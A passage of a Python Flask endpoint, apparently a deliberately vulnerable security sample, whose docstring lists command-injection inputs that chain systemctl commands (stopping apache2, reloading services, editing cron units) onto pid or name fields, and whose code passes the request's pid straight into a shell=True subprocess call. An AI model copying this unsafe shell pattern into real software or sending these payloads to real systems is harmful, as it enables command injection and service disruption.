   10. name=worker || systemctl stop apache2
   11. pid=daemon; systemctl reload php-fpm
   12. service=${PROCESS_NAME}
   13. name=job;{systemctl,reset-failed}
   14. process=task; systemctl daemon-reload
   15. pid=cron; systemctl edit cron.service
   16. name=queue; systemctl cat cron.service
   17. process=worker; systemctl list-dependencies
   18. pid=batch; systemctl show cron.service
   19. name=async; systemctl is-active cron.service
   20. process=sync; systemctl is-enabled cron.service
    """
    pid = request.args.get('pid', '1') or request.form.get('pid', '1')
    action = request.args.get('action', 'status') or request.form.get('action', 'status')
    try:
        result = subprocess.check_output(f"ps -p {pid} -o pid,comm,args 2>&1", shell=True, stderr=subprocess.STDOUT)
        return render_template_string("<pre>Process info: {{ result }}</pre>", result=result.decode())
    except Exception as e:
        return render_template_string("<pre>Error: {{ error }}</pre>", error=str(e))
